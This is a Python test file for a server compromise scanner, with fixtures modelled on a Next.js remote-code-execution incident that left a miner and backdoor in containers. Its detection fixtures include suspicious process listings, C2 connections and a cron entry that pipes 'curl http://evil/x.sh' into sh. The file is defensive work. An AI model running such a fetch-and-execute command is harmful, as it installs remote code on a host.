"""Tests for `operationsdo droplet scan` — the compromise sweep. Fixtures are the real observations from the
2026-08-16 ads.example incident (Next.js 16.0.0 RSC-RCE → miner/backdoor in two containers)."""

from click.testing import CliRunner

from operations.cli import cli
from operations.commands.scan import (
    analyze_procs, analyze_conns, analyze_nextjs, analyze_env, analyze, flagged_count, CHECKS,
)
from operations.commands.verify import check_malware, check_nextjs

REG = "registry.gitlab.com/pamfilico/adsapp-suite/adsapp_monorepo"

# container \t image \t pid \t ppid|uid|state \t comm \t exe \t cwd \t cmdline
PROCS_INFECTED = "\n".join([
    f"adsapp_frontend\t{REG}/frontend:latest\t735175\t734980|1000|S\tnext-server\t/usr/local/bin/node\t/app\tnext-server (v16.0.0)",
    f"adsapp_frontend\t{REG}/frontend:latest\t1346340\t735175|1000|S\tXXjDoPFI\t/tmp/XXjDoPFI (deleted)\t/tmp\t./XXjDoPFI",
    f"adsapp_testclientnextjs\t{REG}/testclientnextjs:latest\t735571\t735529|1000|S\tnpm\t/usr/local/bin/node\t/app\tnpm run start",
    f"adsapp_testclientnextjs\t{REG}/testclientnextjs:latest\t1821328\t735571|1000|S\tredis-server\t/tmp/.kworkerd (deleted)\t/\tredis-server r",
    f"adsapp_testclientnextjs\t{REG}/testclientnextjs:latest\t752207\t735571|1000|Z\tXXKIlKMa\t\t\t",
    f"adsapp_redis\tredis:7.2-alpine\t900\t1|999|S\tredis-server\t/usr/local/bin/redis-server\t/data\tredis-server *:6379",
    f"adsapp_backend\t{REG}/backend:latest\t735931\t735900|10001|S\tgunicorn\t/usr/local/bin/python3.12\t/app\tgunicorn manage:app",
])

PROCS_CLEAN = "\n".join([
    f"adsapp_frontend\t{REG}/frontend:latest\t735175\t734980|1000|S\tnext-server\t/usr/local/bin/node\t/app\tnext-server (v16.2.12)",
    f"adsapp_redis\tredis:7.2-alpine\t900\t1|999|S\tredis-server\t/usr/local/bin/redis-server\t/data\tredis-server *:6379",
    f"adsapp_backend\t{REG}/backend:latest\t735931\t735900|10001|S\tgunicorn\t/usr/local/bin/python3.12\t/app\tgunicorn manage:app",
])

CONNS_INFECTED = "\n".join([
    'adsapp_frontend\t0 0 172.18.0.15:38838 198.51.100.47:33333 users:(("XXjDoPFI",pid=1346340,fd=12))',
    'adsapp_testclientnextjs\t0 0 172.18.0.20:52994 198.51.100.45:443 users:(("redis-server re",pid=1821328,fd=17))',
    'adsapp_backend\t0 0 172.18.0.5:41000 10.0.0.9:25060 users:(("gunicorn",pid=735931,fd=9))',
])

NEXT_RAW = "\n".join([
    f"adsapp_frontend\t{REG}/frontend:latest\t16.0.0|19.2.0",
    f"crawlerapp_frontend\t{REG}/crawlerapp-frontend:latest\t16.2.10|19.2.7",
    f"adsapp_testclientnextjs\t{REG}/testclientnextjs:latest\t16.0.0|19.0.0",
])

ENV_RAW = "\n".join([
    f"crawlerapp_frontend\t{REG}/crawlerapp-frontend:latest\tnode\tNODE_ENV NEXTAUTH_SECRET DROPLET_SSH_KEY_B64 SQLALCHEMY_DATABASE_URI_CORE SPACES_SECRET_KEY_CRAWLERAPP OPENAI_API_KEY_CORE PATH",
    f"adsapp_frontend\t{REG}/frontend:latest\tnode\tNODE_ENV NEXTAUTH_SECRET EMAIL_SERVER_PASSWORD PATH",
    f"adsapp_backend\t{REG}/backend:latest\tappuser\tSQLALCHEMY_DATABASE_URI SECRET_KEY PATH",
])


class FakeConn:
    def __init__(self, procs="", conns="", nxt="", env=""):
        self.m = {"/proc/$p/comm": procs, "nsenter": conns, "node_modules/next": nxt, "Config.Env": env}

    def run(self, cmd, stream=True):
        for k, v in self.m.items():
            if k in cmd:
                return (0, v, "")
        return (0, "", "")


# ── procs ──
def test_procs_flags_deleted_tmp_random_and_impersonation():
    f = analyze_procs(PROCS_INFECTED)
    by_pid = {x["pid"]: x for x in f}
    assert 1346340 in by_pid and "deleted" in by_pid[1346340]["reason"] and "random" in by_pid[1346340]["reason"]
    assert 1821328 in by_pid and "impersonates redis-server" in by_pid[1821328]["reason"]
    assert 752207 in by_pid and "zombie" in by_pid[752207]["reason"]
    # legit redis in the redis image, gunicorn, next-server: not flagged
    assert 900 not in by_pid and 735931 not in by_pid and 735175 not in by_pid


def test_procs_clean():
    assert analyze_procs(PROCS_CLEAN) == []


# ── conns ──
def test_conns_flags_c2_port_and_flagged_pid():
    f = analyze_conns(CONNS_INFECTED, suspicious_pids={1346340, 1821328})
    peers = {x["peer"]: x for x in f}
    assert "198.51.100.47:33333" in peers and "33333" in peers["198.51.100.47:33333"]["reason"]
    assert "198.51.100.45:443" in peers and "flagged process" in peers["198.51.100.45:443"]["reason"]
    assert "10.0.0.9:25060" not in peers  # backend -> managed DB is fine


def test_conns_without_pid_hint_still_catches_port_and_random_name():
    f = analyze_conns(CONNS_INFECTED)
    assert any(x["peer"] == "198.51.100.47:33333" for x in f)
    assert not any(x["peer"] == "198.51.100.45:443" for x in f)  # 443 + "redis-server" name alone isn't enough


# ── nextjs ──
def test_nextjs_floor():
    f = {x["container"]: x for x in analyze_nextjs(NEXT_RAW)}
    assert f["adsapp_frontend"]["vulnerable"] and "16.0.0 < 16.0.7" in f["adsapp_frontend"]["reason"]
    assert f["adsapp_testclientnextjs"]["vulnerable"] and "react 19.0.0 < 19.0.1" in f["adsapp_testclientnextjs"]["reason"]
    assert not f["crawlerapp_frontend"]["vulnerable"]


def test_nextjs_unknown_minor_is_not_flagged():
    f = analyze_nextjs("x\timg\t17.0.0|19.3.0")
    assert not f[0]["vulnerable"]


# ── env ──
def test_env_flags_infra_secrets_only_in_web_facing():
    f = {x["container"]: x for x in analyze_env(ENV_RAW)}
    assert "crawlerapp_frontend" in f
    assert "DROPLET_SSH_KEY_B64" in f["crawlerapp_frontend"]["dangerous"]
    assert "SQLALCHEMY_DATABASE_URI_CORE" in f["crawlerapp_frontend"]["dangerous"]
    assert "adsapp_frontend" not in f      # NEXTAUTH_SECRET/EMAIL_SERVER_PASSWORD are its own
    assert "adsapp_backend" not in f       # backend may hold its DB URI


# ── orchestration + verify integration ──
def test_analyze_and_flagged_count():
    conn = FakeConn(PROCS_INFECTED, CONNS_INFECTED, NEXT_RAW, ENV_RAW)
    from operations.commands.scan import collect
    res = analyze(collect(conn, list(CHECKS)), list(CHECKS))
    assert flagged_count(res) == 3 + 2 + 2 + 1


def test_verify_malware_check_fails_when_infected():
    r = check_malware({}, FakeConn(PROCS_INFECTED, CONNS_INFECTED), None)
    assert not r.passed and "operationsdo droplet scan" in r.message


def test_verify_malware_check_passes_when_clean():
    assert check_malware({}, FakeConn(PROCS_CLEAN, ""), None).passed


def test_verify_nextjs_check():
    assert not check_nextjs({}, FakeConn(nxt=NEXT_RAW), None).passed
    assert check_nextjs({}, FakeConn(nxt="crawlerapp_frontend\timg\t16.2.10|19.2.7"), None).passed
    assert check_nextjs({}, FakeConn(nxt=""), None).skipped


def test_cli_scan_dry_run_lists_checks(tmp_path):
    rc = tmp_path / "x.operationsdorc"
    rc.write_text("[production]\nDROPLET_IP=10.255.255.1\nDROPLET_USER=root\nDROPLET_PASSWORD=pw\n")
    res = CliRunner().invoke(cli, ["-c", str(rc), "-t", "production", "--dry-run", "scan", "procs", "nextjs"])
    assert res.exit_code == 0, res.output
    assert "procs" in res.output and "nextjs" in res.output


def test_cli_scan_unknown_check(tmp_path):
    rc = tmp_path / "x.operationsdorc"
    rc.write_text("[production]\nDROPLET_IP=10.255.255.1\nDROPLET_USER=root\nDROPLET_PASSWORD=pw\n")
    res = CliRunner().invoke(cli, ["-c", str(rc), "-t", "production", "--dry-run", "scan", "bogus"])
    assert res.exit_code != 0 and "Unknown check" in res.output


def test_analyze_host_flags_password_ssh_and_tmp_procs_but_not_upgrade_leftovers():
    from operations.commands.scan import analyze_host
    raw = "\n".join([
        "@@sshd", "permitrootlogin yes", "passwordauthentication yes", "kbdinteractiveauthentication no",
        "@@procs", "780\tsystemd-logind\t/usr/lib/systemd/systemd-logind (deleted)", "830\tunattended-upgr\t/usr/bin/python3.12 (deleted)",
        "4242\tXXjDoPFI\t/tmp/XXjDoPFI (deleted)",
        "@@tmpexec", "/tmp/.kworkerd", "@@cron", "root: * * * * * curl http://evil/x.sh | sh", "@@units", "@@conns", "10.0.0.5:33333", "@@end",
    ])
    f = analyze_host(raw)
    kinds = [x["kind"] for x in f]
    assert kinds.count("sshd") == 2 and "proc" in kinds and "tmpexec" in kinds and "cron" in kinds and "conn" in kinds
    assert not any(x.get("comm") == "systemd-logind" for x in f)
    clean = analyze_host("@@sshd\npermitrootlogin without-password\npasswordauthentication no\n@@procs\n780\tsystemd-logind\t/usr/lib/systemd/systemd-logind (deleted)\n@@tmpexec\n@@cron\n@@units\n@@conns\n@@end\n")
    assert clean == []


# ── web-facing classification (regressions from running CI on the deploy target) ──
from operations.commands.scan import (  # noqa: E402
    CI_RUNNER_NAME_RE,
    WEB_FACING_NAME_RE,
    analyze_env,
)


def _env_line(name, keys, img="img", user="root"):
    return "\t".join([name, img, user, " ".join(keys)])


def test_ui_does_not_match_inside_build_or_suite():
    """`ui` as a bare substring matches b-UI-ld and s-UI-te.

    That made every CI job container (…-build) and every "suite" container look
    web-facing, then flagged them for holding GITLAB_TOKEN — failing real deploys
    on a false positive.
    """
    assert not WEB_FACING_NAME_RE.search("runner-x-project-1-concurrent-0-abc-build")
    assert not WEB_FACING_NAME_RE.search("suite_local_backend")
    assert not WEB_FACING_NAME_RE.search("adsapp_backend")


def test_genuine_web_facing_names_still_match():
    for name in ("adsapp_frontend", "crawlerapp_frontend",
                 "adsapp_testclientnextjs", "adsapp_web", "my-ui", "ui_service"):
        assert WEB_FACING_NAME_RE.search(name), name


def test_ci_runner_containers_are_recognised():
    assert CI_RUNNER_NAME_RE.search("gitlab-runner")
    assert CI_RUNNER_NAME_RE.search("runner-fsn6bqiec-project-83802658-concurrent-0-abc-build")
    assert not CI_RUNNER_NAME_RE.search("adsapp_frontend")


def test_env_scan_skips_ci_job_containers():
    """A CI job legitimately carries GITLAB_TOKEN — that is what it is for.

    Scanning it says nothing about the app's exposure, and made `operationsdo droplet scan` (and
    therefore the deploy job) fail on every droplet-hosted pipeline.
    """
    raw = _env_line(
        "runner-fsn6bqiec-project-83802658-concurrent-0-abc-build",
        ["GITLAB_TOKEN", "DROPLET_PASSWORD", "CI_JOB_ID"],
    )
    assert analyze_env(raw) == []


def test_env_scan_still_flags_a_real_frontend_holding_infra_secrets():
    raw = _env_line("adsapp_frontend", ["GITLAB_TOKEN", "SQLALCHEMY_DATABASE_URI", "PORT"])
    findings = analyze_env(raw)
    assert len(findings) == 1
    assert findings[0]["dangerous"] == ["GITLAB_TOKEN", "SQLALCHEMY_DATABASE_URI"]
